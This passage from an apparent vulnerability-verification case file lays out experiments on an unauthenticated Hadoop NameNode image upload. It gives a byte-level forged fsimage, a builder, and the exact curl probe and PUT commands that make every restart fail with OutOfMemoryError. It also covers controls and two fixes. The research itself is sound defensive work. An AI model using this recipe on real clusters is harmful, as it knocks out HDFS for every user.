  INSTR="-XX:+PrintCommandLineFlags -Xloggc:$S/gc.log -XX:+PrintGCDetails -XX:+PrintGCDateStamps \
         -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=$S/"
  ( $SCOPE HDFS_NAMENODE_OPTS="$INSTR" /usr/bin/prlimit --nofile=65536:65536 \
      /bin/sh -c 'cat /proc/$$/limits > "$0"/limits.txt; exec "$@"' "$S" $HD/bin/hdfs namenode > $S/nn.out 2>&1
    echo "exit=$? $(date +%s%3N)" > $S/exit ) &
  ```
  `HEAPENV` is `HADOOP_HEAPSIZE_MAX=2g` or empty (JVM default). The `nofile` limit is set with `prlimit` **inside** the
  scope (U31 amendment A2: sudo/PAM resets the shell's `ulimit`). `limits.txt` is the JVM's own `/proc/<pid>/limits`,
  because `sh` and `hdfs` `exec` into the JVM. The limit is environment only: this path opens a handful of files.
  Stopping a running NameNode: `kill -TERM <java pid>` (what `hdfs --daemon stop` does), wait ≤ 60 s for `exit`.
  - **DataNode** (bystander; holds the victim file): `HADOOP_HEAPSIZE_MAX=1g hdfs --daemon start datanode`, the same scope
    and prlimit method.
- **Budget (V7):** the NameNode heap. **2 GiB** (`HADOOP_HEAPSIZE_MAX=2g`, *explicit deployment budget*, the standing
  rule's ideal) and the **JVM default** (no variable, as shipped: 30.0 GiB on pc85, recorded per start from
  `PrintCommandLineFlags`). The VM-limit flavour does not depend on the heap, so these two budgets bracket the claim.
  An optional single start at 8 GiB maps the `Java heap space` flavour (§2.8). No direct memory and no container are
  involved.
- **Heap dumps:** `HeapDumpOnOutOfMemoryError` on every start. A refused allocation triggers the dump, and the dump is
  small: the heap of a NameNode that has just started, with the 8 GiB array never created. Analyse the dump of start 1 of
  each run (used heap, the largest arrays, thread `main` as the thrower; U31's `hprof-oome.py`), then delete all dumps,
  keeping size and sha256 prefix. `-XX:OnOutOfMemoryError` is not needed: no timer is measured.

### 2.4 Ceiling arithmetic

- **C (contract):** none. **Requested:** `Object[2147483647]` = 8 GiB + 16 B with compressed oops (both budgets are below
  32 GiB). The VM refuses it before any heap check. **K:** no counter.
- **Bytes sent:** the 96-byte image (plus ≈ 250 B of HTTP request headers); the ratio requested/sent ≈ 9 × 10⁷.
- **Baseline B** of a starting NameNode (the heap at the failure) is expected at 30–150 MB at either budget, read from
  the GC log and the dump. The prediction does not depend on B for the VM-limit flavour.
- **`Java heap space` flavour (optional A-HS):** `numKeys` = 1,073,741,823 → `Object[]` of 4,294,967,308 B. Parallel GC
  old max ≈ 2/3 H: 2 GiB → ≈ 1.33 GiB → OOM after `Full GC (Allocation Failure)`; 8 GiB → ≈ 5.33 GiB > 4 GiB + B →
  allocated → NPE path (step 9). Predicted boundary H ≈ 6.0–6.5 GiB. Not searched; one start at 8 GiB only.
- **Time per start:** JVM start + NN init to the image load ≈ 5–20 s (the image is 96 B). The 300 s per-start deadline is
  generous.

### 2.5 The forged image (byte-level) and the builder

**Builder:** [`harness/mkimage.py`](harness/mkimage.py) (sha256 `c5971d10de53834b2bae11eac36b6ed263159ba029492d41a6fa391c07ba9d20`,
102 lines, Python 3, no dependencies, run with `python3 -I`). Modes:
`forged OUT --txid T [--lv -67] [--keys K] [--tokens 0] [--site sm|cm] [--no-inode] [--ns-from REAL]` and
`rebase OUT --txid T --src REAL`. **Checker:** [`harness/ImgCheck.java`](harness/ImgCheck.java) (sha256
`025932152866eeab5d51674367e77cfc224b64f0ab4de1a721c89f9a513b58ab`). It is compiled against the distribution
(`hadoop-hdfs`, `hadoop-hdfs-client`, `hadoop-common`, `common/lib/*`) and parses the magic, the `FileSummary`
(`FSImageUtil.loadSummary`) and every section header with Hadoop's own `FsImageProto` classes, as `loadInternal` does,
without allocating from the counts. Both were tested on 2026-12-08 against the 3.4.2 jars in a scratch directory (no
daemon). Stage 2 runs `ImgCheck` on every built image and on the installed `fsimage_T`, and saves its output.

**Layout** (protobuf wire format; every section is one `writeDelimitedTo` message, i.e. varint length + message):

| Offset | Bytes | Content |
|---|---|---|
| 0 | 8 | magic `48 44 46 53 49 4d 47 31` (`HDFSIMG1`) |
| 8 | 5 | `NS_INFO`: `04` · `30 <varint T>` (field 6 `transactionId` = T; with `--ns-from`, also every other `NameSystemSection` field copied from the real image) |
| 13 | 7 | `INODE`: `06` · `08 81 80 01` (field 1 `lastInodeId` = 16,385 = `ROOT_INODE_ID`) · `10 00` (field 2 `numInodes` = 0) |
| 20 | 13 | `SECRET_MANAGER`: `0c` · `08 00` (`currentId` 0) · `10 00` (`tokenSequenceNumber` 0) · `18 ff ff ff ff 07` (field 3 **`numKeys` = 2,147,483,647**) · `20 00` (`numTokens` 0) |
| 33 | 59 | `FileSummary`, delimited: `3a` · `08 01` (`ondiskVersion` 1) · `10 bd ff ff ff 0f` (`layoutVersion` = −67 as `uint32`, the 5-byte form the Saver writes) · three `22 …` `Section` entries {name, length, offset}: (`NS_INFO`, 5, 8), (`INODE`, 7, 13), (`SECRET_MANAGER`, 13, 20) |
| 92 | 4 | `00 00 00 3b` = 59, the length of the delimited summary (`saveFileSummary`, `FSImageFormatProtobuf.java:786-793`) |

Example with T = 1,000,020 and without `--ns-from`: 96 bytes, sha256 `84af3f2d65e5d5eae2bd5eb10c32959b11492452c216266d133e09f679080a47`.
`ImgCheck` prints `ondisk 1 layout -67 codec ''`, `NS_INFO … transactionId: 1000020`, `INODE … lastInodeId: 16385
numInodes: 0` and `SECRET_MANAGER … numKeys: 2147483647 numTokens: 0`. The layout version used in each run is the first
field of the disclosed storage info (−67 = `NVDIMM_SUPPORT`, the newest 3.4.2 feature, expected).

**Variants** (same shape, one field changed):

| Payload | Command | Use |
|---|---|---|
| **P-T** | `forged t.img --txid T --ns-from real.img` (`numKeys` 2³¹ − 1) | T arms, I1 |
| **P-CS** | `forged cs.img --txid T --ns-from real.img --keys 0` (a truthful count, matching the 0 keys that follow) | CS |
| **P-HS** | `--keys 1073741823` | A-HS |
| **P-CM** | `--site cm` (`CACHE_MANAGER` `nextDirectiveId` 1, **`numPools` 2³¹ − 1**, `numDirectives` 0) | A-CM |
| **P-NPE** | `--no-inode` (the report's image: `NS_INFO` + `SECRET_MANAGER` only) | A-NPE |
| **P-CW** | `rebase cw.img --txid T --src real.img`: the real image with every section unchanged and a new `NS_INFO` (`transactionId` = T) appended; the summary points to it. Refuses compressed or sub-sectioned sources | CW, I1-CW, I2-CW |

`real.img` is the NN's current image, downloaded **without credentials** with
`curl -sS -o real.img "http://pc85.cloudlab.umass.edu:9870/imagetransfer?getimage=1&txid=latest"` (GET path,
`ImageServlet.java:150-156`; report §1.2: streams a file through a 4 KiB buffer, no OOM). The attacker thus copies the
real generation stamps and block ids into `NS_INFO`. Why P-CW is rebased: an unmodified real image uploaded under T
would load with its own `transactionId` G. The NN would then set the next txid to G + 1 and refuse to start ("Cannot
start writing at txid G+1 when there is a stream available for read", `FSEditLog.java:339`). That is a start failure
with no OOM, so it is not a well-formed control. (Noted only, not run.)

### 2.6 Workload, procedure and environment

**Layout:** `pc85` only. Lock `mkdir /mydata/s4/NODE-LOCK` with an owner line (as U31); release it at the end. Run data:
`/mydata/jingsong-oom/U34/` (`golden/`, `dist-*`, `runs/<run>/`, `harness/`), never `/proj`. One NameNode and one
DataNode (bystander). No SecondaryNameNode and no YARN. The attacker client is `curl` run on `pc85` as the experiment
user against the FQDN (not loopback). It uses no Hadoop client and no user name: an unauthenticated network peer.
The victim probe is `HADOOP_USER_NAME=victim hdfs dfs -cat /user/victim/keep.bin | sha256sum` every 10 s, logging epoch
ms and the outcome (client-only settings `ipc.client.connect.max.retries=1`,
`ipc.client.connect.max.retries.on.timeouts=1`).

**Golden state (once, step G):** format with `hdfs namenode -format -clusterId CID-u34`, giving `fsimage_0`. Start the NN
(4 GiB) and the DN. As the superuser: `mkdir -p /user/victim`, `chown victim`; write `keep.bin` (1 MiB from
`/dev/urandom`, sha256 recorded) as `victim`; `hdfs dfsadmin -safemode enter`, `-saveNamespace`, `-safemode leave`,
giving `fsimage_G`. Stop both. Then **remove `fsimage_0` and `fsimage_0.md5` from the golden name dir** (the format-time
empty image, superseded by `fsimage_G`; the NN would drop it at its next checkpoint), so that the golden has exactly
**one image**. Record the golden listing with sizes and sha256s, G, and `seen_txid`. Check by starting a copy once: the
start succeeds and `keep.bin` matches.

**Per run** (`runs/<arm>-<n>/`, fresh copies, never reused):
1. **Restore** with `cp -r golden/{name,data} run/`. Plain `cp -r` gives fresh mtimes, so the loaded image is younger
   than 2,700 s: the recent-image check depends on the txid, and the NN does not save a new image at start
   (`FSImage.java:869-881`). Write the config with `mkconf.sh`.
2. **Baseline start** (s0) at the arm's heap. Ready = NN JMX `NameNodeStatus` `State` = `active` and `hdfs dfs -ls /`
   exits 0 within 180 s. Start the DN, wait for 1 live DN, start the probe, record 60 s of probe successes, and take
   listing **L1** (name/current: names, sizes, sha256 of every file except `in_use.lock` and `edits_inprogress_*`, which
   are listed by name).
3. **Attacker** (the `curl` lines are kept in `attack.log` with response headers and bodies):
   - **P1** (storage-info probe): `curl -sS -D p1.hdr -o p1.body -X PUT --data-binary '' "$U/imagetransfer?txid=1&storageInfo=-1:0:0:x&File-Length=1"`
     → expect `HTTP/1.1 403 This namenode has storage info <SI> but the secondary expected -1:0:0:x`. SI is parsed
     from the status line, or from the body if the phrase is generic.
   - **P2** (txid probe): `…?txid=1&storageInfo=<SI>&File-Length=1` with an empty body → expect 409 "Rejecting a fsimage
     due to small time delta and txnid delta … txnid delta since previous checkpoint is <1−G> expecting at least
     1000000". So G = 1 − delta, and **T = G + 1,000,000**. Safety: if P2 is not refused, its empty body cannot match
     `File-Length=1` → 410, nothing installed (`Util.java:307-314`). Its stale concurrency entry has txid 1 < T (§2.1 A.2).
   - **GET** `real.img` (above), then build the arm's payload with `mkimage.py`, then run `ImgCheck`.
   - **Purge pre-registration (before P3).** From L1: the images are {`fsimage_G`}, and only the current in-progress
     segment exists. Predicted purge after P3: retained {T, G}; images older than G: none; `purgeLogsFrom` = max(0,
     G + 1 − 10⁶) = 0; **deleted: nothing**. Expected NN log: "Going to retain 2 images with txid >= G" and "Purging logs
     older than 0". **If L1 has more than one `fsimage_*`, or any second in-progress segment, abort the run before P3**
     (invalid run, nothing uploaded). **Never more than one accepted PUT per run.** A second planted image would become
     the retention floor and could delete the real image and edits. That purge is not the OOM and is never tested.
   - **P3** (upload): `curl -sS -D p3.hdr -o p3.body -X PUT -H "X-MD5-Digest: <md5 of payload>" --data-binary @<payload>
     "$U/imagetransfer?txid=$T&storageInfo=<SI>&File-Length=<bytes>&imageFile=IMAGE"` → expect **200**, empty body.
4. **After the upload:** listing **L2** = L1 + `fsimage_<T, 19 digits>` (sha256 = payload) + `fsimage_<T>.md5`
   (`<md5> *fsimage_…`), with no `fsimage.ckpt_*` and nothing removed (unchanged sha256s). `ImgCheck` on the installed
   file. NN log: "Downloaded file fsimage.ckpt_… size <bytes> bytes." The NN keeps serving for a 60 s hold (probe
   100 %): the running NN does not parse the upload.
5. **Operator restart:** stop the NN (`kill -TERM`). The DN keeps running (it retries) except in CS (§2.8).
6. **Starts s1, s2, s3** (exactly 3; each one fresh, ≥ 10 s apart, each in its own dir `s<k>/`). Wait for `exit` with a
   300 s deadline. If a start predicted to fail is still alive at the deadline, record that, check readiness, and stop
   it. Record `exit`, `nn.out` (the "Planning to load image: FSImageFile(file=…)" line, every "Failed to load image
   from" line, the first `OutOfMemoryError` with the 15 frames below it, "Exiting with status …", `SHUTDOWN_MSG`),
   `limits.txt`, the `PrintCommandLineFlags` line, `gc.log`, the dump (if any), the listing after the start (expected =
   L2), and the probe timeline (failing from the stop on).
7. **Recovery** (T, I1 and A-* arms): `rm name/current/fsimage_<T> name/current/fsimage_<T>.md5`, then start s4 (normal).
   Ready within 180 s; log "Loaded image for txid G"; the probe passes again with the golden sha256; `hdfs fsck /`
   HEALTHY, 1 block; listing = L1 except the edit segments the NN rolled.
8. **Stop** the NN and the DN; check that no Hadoop JVM is left (`pgrep -af 'proc_(namenode|datanode)'`). Trim the run
   folder: keep logs, listings and excerpts, delete dumps after analysis, delete data copies at the end of the arm.

### 2.7 Instruments

| What | How | When | Independent of K? |
|---|---|---|---|
| **Endpoint and site** | `nn.out` of every start: the OOM line and its stack, "Failed to start namenode.", "Exiting with status 1: …", `SHUTDOWN_MSG`; `exit` (status + epoch ms) | every start | yes |
| **Which image was attempted (fallback)** | every "Planning to load image: FSImageFile(file=…, cpktTxId=…)" and "Failed to load image from …" line; "Loaded image for txid …" on success | every start | yes |
| **U** (requested size) | the declared count read by Hadoop's own parser (`ImgCheck` on the installed file) + the OOM message; heap at failure from `gc.log` and the dump (used heap ≈ B, no array ≥ 1 MiB from the image, thrower `main`). A-HS: `Full GC (Allocation Failure)` before the OOM | per start | yes |
| **K** | none counts D1 (no counter). Bytes sent: payload size and `File-Length` | per run | it is the counted side |
| **Budget** | `PrintCommandLineFlags` (`-XX:MaxHeapSize`, `UseParallelGC`, `UseCompressedOops`); `limits.txt`; `systemd-run` scope properties | every start | — |
| **Name dir** | listings L1, L2, after every start, after recovery (names, sizes, sha256, `seen_txid` content) | per step | — |
| **Interface** | `attack.log`: P1/P2/P3 status lines, reason phrases, bodies, GET size and sha256 | per run | — |
| **Service** | probe timeline (success, latency) | 10 s | — |

### 2.8 Arms, predictions and stopping budget

Every arm uses the same build (except I1/I2), flags, golden and procedure; 2 GiB unless stated. A **start** counts as
"OOM" only if its `nn.out` shows the predicted OOM line before "Exiting with status 1" and the planted file is the
attempted image.

| Arm | Runs × starts after the upload | Payload / change | Prediction (pre-registered) |
|---|---|---|---|
| **R0** reachability | 1 × 0 (no PUT) | steps 1–3 up to the GET; P1 and P2 only | 403 with SI in the reason phrase; 409 disclosing G; GET 200 = `fsimage_G` byte-identical (sha256); listing unchanged. If neither the phrase nor the body discloses SI, record that and get SI from `versionRequest` on the NN RPC port (`NamenodeProtocol`, any user under `simple`) before any T run (an O-row; the 403 claim is then refuted) |
| **T-2G** test | **3 × 3** | P-T, H = 2 GiB | baseline start OK; P3 200; nothing purged; NN keeps serving; **each of the 9 starts**: one "Planning to load image … fsimage_<T>", no "Planning … fsimage_G", no "Failed to load image from", `java.lang.OutOfMemoryError: Requested array size exceeds VM limit` at `java.util.ArrayList.<init>` ← `org.apache.hadoop.util.Lists.newArrayListWithCapacity(Lists.java:131)` ← `FSImageFormatProtobuf$Loader.loadSecretManagerSection(FSImageFormatProtobuf.java:536)` ← `loadInternal(:473)` ← `load(:247)` ← `FSImageFormat$LoaderDelegator.load(FSImageFormat.java:228)` ← `FSImage.loadFSImage(FSImage.java:967)` ← `(:951)` ← `loadFSImageFile(:810)` ← `loadFSImage(:741)` ← `recoverTransitionRead(:339)` ← `FSNamesystem.loadFSImage(FSNamesystem.java:1275)` ← `loadFromDisk` ← `NameNode.loadNamesystem(NameNode.java:817)` ← `initialize(:904)` ← … ← `main`; "Exiting with status 1"; exit=1 within 60 s of the start; no GC before the OOM; dump used heap ≈ B. Recovery 3/3: starts, `keep.bin` sha256 = golden, fsck HEALTHY |
| **T-def** test | **3 × 3** | P-T, no `HADOOP_HEAPSIZE_MAX` (MaxHeapSize 32,210,157,568) | as T-2G, 9/9 |
| **CS** control (truthful count) | 3 × 3 | P-CS (`numKeys` 0, matching data). **The DN is stopped before s1 and not restarted** (the forged namespace does not know its block; a running DN would be told to delete it) | no OOM, 9/9 starts succeed: "Loaded image for txid T", NN active, `hdfs dfs -ls /` exits 0 and shows an **empty root**. The upload replaced the namespace: an integrity side finding, recorded and not pursued. No recovery step (the run's copy is discarded) |
| **CR** control (refused upload) | 3 × 3 | P-T with a wrong `storageInfo` (last character changed) in P3 | P3 → 403 with the disclosure text; listing = L1 (no `fsimage_T`, no `.ckpt`); 9/9 starts succeed with "Loaded image for txid G" and `keep.bin` intact |
| **CW** control (well-formed upload) | 3 × 3 | P-CW (the real namespace rebased to T); DN running | P3 200; 9/9 starts succeed with "Loaded image for txid T"; `keep.bin` sha256 = golden; fsck HEALTHY; no OOM |
| **I1** intervention (bounded pre-allocation) | 3 × 3 (+ recovery) | `dist-i1`: in `loadSecretManagerSection` and `loadCacheManagerSection`, initial capacities `Math.min(n, 1024)`, and every `parseDelimitedFrom` that returns `null` before the declared count → `throw new IOException("<SECTION> section truncated: <i> of <n> entries")`. Diff saved as `harness/i1/i1-FSImageFormatProtobuf.java.diff` | no OOM in 9/9; each start: "Failed to load image from FSImageFile(file=…fsimage_<T>…)" + `IOException … SECRET_MANAGER section truncated: 0 of 2147483647 entries`, then "Failed to load FSImage file, see error(s) above", exit=1, **no attempt at `fsimage_G`** (F1). **I1 removes the OOM, not the outage.** Recovery 3/3 |
| **I1-CW** | 1 × 3 | `dist-i1`, P-CW | starts 3/3 (the bound does not stop a valid image) |
| **I2** intervention (validate on upload) | 3 × 3 | `dist-i2`: in `doPut`, after `handleUploadImageRequest` and before `saveDigestAndRenameCheckpointImage`, open each received `fsimage.ckpt_<T>` (`nnImage.getStorage().getFiles(NameNodeDirType.IMAGE, NNStorage.getCheckpointImageFileName(txid))`) and check magic, `FSImageUtil.loadSummary`, and that each declared count (`SECRET_MANAGER` keys + tokens, `CACHE_MANAGER` pools + directives, `STRING_TABLE` entries, `INODE` inodes) is ≤ its section's length in bytes (each delimited element takes ≥ 1 byte). On failure delete the ckpt files and throw `IOException`. Diff `harness/i2/i2-ImageServlet.java.diff` | P3 → **410** "PutImage failed. java.io.IOException: … SECRET_MANAGER declares 2147483647 entries in 13 bytes"; no `fsimage_T`, no `.md5`, no `.ckpt`; 9/9 starts succeed with `keep.bin` intact: I2 removes both the OOM and the outage |
| **I2-CW** | 1 × 3 | `dist-i2`, P-CW | P3 200, starts 3/3 (a valid upload is still accepted) |
| **A-NPE** (F2 check) | 1 × 1 (+ recovery) | P-NPE (no `INODE` section) | no OOM: `NullPointerException` at `ConcurrentHashMap.get` ← `StartupProgress.lazyInitStep(StartupProgress.java:282)` ← `endStep(:128)` ← `loadInternal(FSImageFormatProtobuf.java:470)`, logged as "Failed to load image from …fsimage_<T>", then "Failed to load FSImage file", exit=1, no attempt at `fsimage_G` (F1 again) |
| **A-CM** (second site, optional) | 1 × 3 (+ recovery) | P-CM | 3/3 OOM "Requested array size exceeds VM limit" at `loadCacheManagerSection(FSImageFormatProtobuf.java:557)` ← `loadInternal(:480)` |
| **A-HS-2G** (`Java heap space` flavour, optional, labelled) | 1 × 3 (+ recovery) | P-HS, 2 GiB | 3/3 `OutOfMemoryError: Java heap space` at `:536`, preceded by `Full GC (Allocation Failure)` in `gc.log`; exit=1 |
| **A-HS-8G** (optional) | 1 × 1 (+ recovery) | P-HS, `HADOOP_HEAPSIZE_MAX=8g` | no OOM: the 4 GiB array is allocated (OU step ≈ 4 GiB in `gc.log`), then `NullPointerException` at `DelegationTokenSecretManager.loadSecretManagerState(DelegationTokenSecretManager.java:202)` → "Failed to load image from" → exit=1, no fallback |

**Outcome rows (any T start):**

| # | Observation | Reading |
|---|---|---|
| O1 | the predicted OOM at `:536`, exit 1, planted file attempted, 3 × 3 per heap, baseline and recovery OK | mechanism confirmed; endpoint OOM (VM limit) at every start → with V1–V7: `verified-OOM · deployment` → true positive (owner rule met) |
| O2 | some starts OOM, others do not (any start that succeeds or fails without the OOM) | **owner rule not met at that heap** (not stable). Record n/9; verdict `retry`, or `false positive` if no start OOMs |
| O3 | P3 refused (403/409/410) or the file not installed | the upload claim is refuted at defaults → false positive, unless the cause is a run error (then rerun) |
| O4 | NPE/IOException instead of the OOM | image construction wrong (compare with A-NPE/`ImgCheck`); fix the builder (dated amendment) and rerun; not a verdict |
| O5 | the NN falls back to `fsimage_G` (a "Planning to load image … fsimage_G" line after the failure) | F1 refuted; record. With an OOM at each start it is still O1 for the endpoint; the Result line must say so |
| O6 | the purge deleted something (L2 ≠ L1 + 2 files) | rule broken: stop the arm, record, report to the owner before continuing |
| O7 | the start stays alive past the 300 s deadline | invalid start; record and investigate (e.g. blocked on the in-use lock) |

**Stopping budget:** each start ends with its exit or the 300 s deadline; normal starts must be ready within 180 s. Whole
stage 2: ≤ 35 runs and ≤ 4 h of node time (≈ 3–6 min per run, ≈ 31 runs if all optional arms run, plus ≈ 20 min to build
`dist-i1`/`dist-i2` and compile `ImgCheck`). Order: R0, T-2G, T-def, CR, CS, CW, I1, I1-CW, I2, I2-CW, A-NPE, then the
optional arms as time allows. No arm beyond this list, and no second accepted upload in any run.

**Diagnostic builds (I1, I2):** U31's `mkdiag.sh` method. Copy `FSImageFormatProtobuf.java` (I1) or `ImageServlet.java`
(I2) from `pc85`'s tree `/mydata/jingsong-s4/hadoop-base/hadoop-hdfs-project/hadoop-hdfs/src/main/java/…` and check the
sha256 (`c29449f3…` / `45bd9fd2…`). Patch with a small script and save the diff. Compile with
`javac -nowarn -source 8 -target 8 -cp $(dist-base/bin/hadoop classpath)`. Replace `FSImageFormatProtobuf*.class`
(resp. `ImageServlet*.class`) in `dist-i1` (resp. `dist-i2`)`/share/hadoop/hdfs/hadoop-hdfs-3.4.2.jar` with `jar uf`, and
record both jars' sha256. Never modify `/mydata/jingsong-s4/hadoop-base`. The unmodified `dist-base` must give O1 (T
arms).

**Cleanup:** after every run and at the end: no NameNode or DataNode JVM left, the probe stopped, dumps analysed and
deleted, the lock removed. `/mydata/jingsong-oom/U34/` trimmed to the golden, logs and listings (no data copies, no
`dist-*` unless needed for an amendment). `S1`, `S1-holder` and `U31` untouched.

### 2.9 Verification mapping and owner rules

- **Owner rule (2026-12-07), exact pass criterion:** for each budget claimed (2 GiB and the JVM default), **3 of 3
  independent runs** (fresh restored name dir, one upload, operator restart), and in **each run all 3 starts after
  planting** fail with `OutOfMemoryError: Requested array size exceeds VM limit` at `FSImageFormatProtobuf.java:536`
  with exit status 1, i.e. **9/9 starts**. In addition, the same run's baseline start before the upload and its recovery
  start after removing the two files both succeed. Anything less at a budget is O2 for that budget.
- **V1** = T-2G and T-def (9/9 starts each). **V2** = CS (truthful count), CR (refused upload), CW (well-formed upload),
  3 × 3 each, no OOM. **V3** = the declared count measured by Hadoop's own parser on the installed file vs the counted
  bytes (96 B, `File-Length`), plus the heap at failure from `gc.log` and the dump (≈ B: nothing else filled the heap; the
  holder is the refused request, owner ruling 2026-12-06 on refused single allocations, as U3). **V4** = I1 (removes the
  OOM, 9/9) and I2 (removes the OOM and the outage, 9/9), with I1-CW/I2-CW for throughput. **V5** = the stack in `nn.out`
  + `exit` + `gc.log` + dump per start. **V6** = every setting at its shipped default (§2.3; no capacity constraint
  exists on D1). **V7** = 2 GiB (standing rule) and the JVM default 30.0 GiB (shipped); the VM-limit flavour does not
  depend on the heap.
- **Scope rules applied:** reachable interface (port 9870 open at defaults, no credentials under `simple`; 3-b level
  *unauthenticated client*, any host that reaches 9870). Harm to others: the NameNode cannot start, so every HDFS user
  and every DataNode loses service. A refused single allocation counts (owner 2026-12-06), labelled *Requested array
  size exceeds VM limit* (A-HS labelled *Java heap space*). Default deployment per `node-requirements.md` (`simple`
  auth, daemons started one by one, no 2NN).

### 2.10 HA, SecondaryNameNode and JournalNodes (noted, not run)

- **SecondaryNameNode** (started by `start-dfs.sh`, not in this layout). It registers the same servlet
  (`SecondaryNameNode.java:496-497`), but a PUT to it fails: there is no NameNode in its context for the state check
  (`ImageServlet.java:575-576` → `NameNodeHttpServer.getNameNodeFromContext` returns `null`). After a planted upload,
  the NN advertises `mostRecentCheckpointTxId` = T (`FSImage.java:1471-1472`). The 2NN's next `doCheckpoint` asks for
  edits from T + 1 (`SecondaryNameNode.java:555-556`): with no such segment its checkpoints fail with "Found no edit
  logs to download" (`:397-400`). It downloads and loads the planted image only if the first segment starts exactly at
  T + 1 (`:402-426`). Hitting that needs a txid aligned with a segment start, through `IMAGE_ROLLBACK` (no recent-image
  check) or within the 45-min time window (once 2,700 s have passed since the last checkpoint, any txid passes). Not
  designed. Also, an upload refused at the recent-image check leaves its concurrency entry (§2.1 A.2), so one refused
  request with txid 2⁶³ − 1 would make every later checkpoint upload return 409 until the NN restarts. That is a
  checkpoint denial, not an OOM; noted for the owner.
- **HA (QJM).** A standby refuses PUTs (417, `:577-584`). The active and the observer accept them. A planted active fails
  at its next start as here, but the standby takes over, so the blast radius is one NN until the next failover/restart.
  An observer stores and loads its own local image the same way. JournalNodes hold only edits; their servlet streams
  segments (report §1.6) and is out of the default deployment.
- **`IMAGE_ROLLBACK` variant:** `imageFile=IMAGE_ROLLBACK` skips the recent-image check (`:637-638`), and the loader
  considers rollback images as well (`FSImage.java:681-682`). The same OOM is expected; not run.

### 2.11 Owner calls (open)

1. **Payload-independent outage (F1).** Any malformed planted image (I1's build, P-NPE, even random bytes) also stops
   every start, without an OOM, because the loader never falls back to an older txid. The OOM is how *this* payload
   fails, not what makes the NameNode unrecoverable. Does the case count as an OOM true positive when I1 removes the OOM
   but not the outage? The design records both. The proposed Result line names the OOM endpoint and states that the
   outage does not depend on it. I2 removes both.
2. **Restart-time endpoint:** answered by the 2026-12-07 rule (counts only with stable reproduction, §2.9). Confirm that
   **3 starts per run × 3 runs per budget** is the intended reading of "every restart fails, 3/3".
3. **Golden with one image** (the format-time `fsimage_0` removed by hand so that one upload purges nothing). Acceptable?
4. **Side findings, not OOM, not tested beyond what the controls show:** CS/CW show that an unauthenticated upload
   **replaces the namespace** at the next start (CS: an empty root); two uploads could purge the real images and edits
   (report §1.3); one refused upload can block checkpoint uploads (§2.10). Record them for the owner? (Not filed as
   candidates.)
5. **Budgets:** 2 GiB + JVM default only (the VM-limit flavour does not depend on the heap); intermediate budgets are not
   run. A-HS is labelled and optional.
6. **Network position:** the attacker runs on `pc85` against the FQDN. A run from a second host is left to stage 3-b
   (code says the same; `0.0.0.0:9870`).

`sha256 of §1–§2 at freeze: dd21363c41b15eed845c41e003d9c846e7062b72f74bd73ee87f5a915c77d70e` · computed over the lines from `## 1. Candidate` through the line before this one (`awk '/^## 1\. Candidate/{f=1} /^.sha256 of §1–§2 at freeze/{f=0} f' <case file> | sha256sum`), frozen 2026-12-08 · amendments after the freeze: dated, with reason.

## 3. Runs (stage 2)

Stage 2: a fresh OOM-agent session working as Jingsong (it did not write the design), 2026-12-07 23:17 – 2026-12-08 01:01
MST on pc85 (UTC − 7; the NameNode log prints UTC). Freeze hash re-computed before any run: equal to the recorded value.
Amendments, each written before the runs it affects: [`amendments.md`](amendments.md) — **A1** the coordinator's answers to
§2.11 (as designed; 3 × 3 per budget; golden with one image; side findings as owner notes; budgets 2 GiB + JVM default;
attacker on pc85), **A2** harness as built (upload headers `Content-Type: application/octet-stream` +
`Content-Transfer-Encoding: binary` as Hadoop's own uploader sends them; golden details), **A3** a log-line fix. No design
change; no O4/O6 row fired, so no builder fix and no stop.

### 3.1 Environment and audit

- **Node** `pc85.cloudlab.umass.edu` only; lock `/mydata/s4/NODE-LOCK` (owner `jingsong-U34-oom-stage2`) 23:18:19 – 01:00:46
  MST (node time 1 h 42 min, cap 4 h); 28 runs (cap 35) + the golden build and its check start. Kernel `5.15.0-203-generic`,
  32 cores, 125 GiB, swap 8 GiB unused; every NameNode in a transient scope with `MemorySwapMax=0`. OpenJDK `1.8.0_514`,
  Parallel GC, compressed oops (from `PrintCommandLineFlags` of every start).
- **Builds:** `dist-base` = copy of the read-only distribution, hdfs jar `87f1a7ae…` (unmodified; every T arm); `dist-i1`
  (jar `9838609e…`; diff [`harness/i1/i1-FSImageFormatProtobuf.java.diff`](harness/i1/i1-FSImageFormatProtobuf.java.diff));
  `dist-i2` (jar `c93e172d…`; diff [`harness/i2/i2-ImageServlet.java.diff`](harness/i2/i2-ImageServlet.java.diff)); build logs
  `harness/i*/build-i*.log`. Source files sha256-checked (`c29449f3…`, `45bd9fd2…`).
- **Configuration (V6):** U31's `mkconf.sh` only (`fs.defaultFS`, `hadoop.tmp.dir`, name and data dirs,
  `dfs.replication=1`; `logs/<run>/conf-diff.txt`). Read back per run with `hdfs getconf` (`logs/<run>/getconf.txt`):
  `simple`, `HTTP_ONLY`, `0.0.0.0:9870`, checkpoint period 3600, txns 1000000, retained 2, extra edits 1000000, extra segments
  10000, bandwidth 52428800, buffer 4096, compress false, parallel load false, recent-image check true, no HA, no 2NN. No
  capacity constraint covers D1.
- **Budget (V7), every start:** `MaxHeapSize` 2,147,483,648 (2 GiB arms), **32,210,157,568** (T-def, no
  `HADOOP_HEAPSIZE_MAX`: the shipped JVM default, 30.0 GiB on pc85), 8,589,934,592 (A-HS-8G). `nofile` 65,536/65,536 in every
  start's `limits.txt` (= the JVM's `/proc/<pid>/limits`; prlimit inside the scope, U31 A2). DataNode 1 GiB, same method.
- **Golden** (A2; `logs/golden/`): `CID-u34`; `/user/victim/keep.bin` 1 MiB, sha256 `f98b038a…`; saveNamespace → **G = 11**;
  `fsimage_0` + `.md5` removed by hand (A1 item 3), leaving one image `fsimage_11` (650 B), `edits_1-11`,
  `edits_inprogress_12`. Check start of a copy: ready, "Loaded image for txid 11", `keep.bin` matches.
- **Every run's L1** (after the baseline start): one image (`fsimage_11`), one in-progress segment (`edits_inprogress_13`;
  the baseline start finalized `edits_12-12`), `seen_txid` 13. The abort-before-P3 rule never fired (28/28).
- **Attacker:** `curl` on pc85 against `http://pc85.cloudlab.umass.edu:9870`, no Hadoop client, no user name, no credentials.

### 3.2 Reachability (R0, and the same steps in every run)

| Step | Result (28/28 runs identical) | Prediction |
|---|---|---|
| P1 `PUT …?txid=1&storageInfo=-1:0:0:x&File-Length=1` | `HTTP/1.1 403 This namenode has storage info -67:1896661454:1796711093395:CID-u34 but the secondary expected -1:0:0:x` (the NN's string **in the reason phrase**) | met |
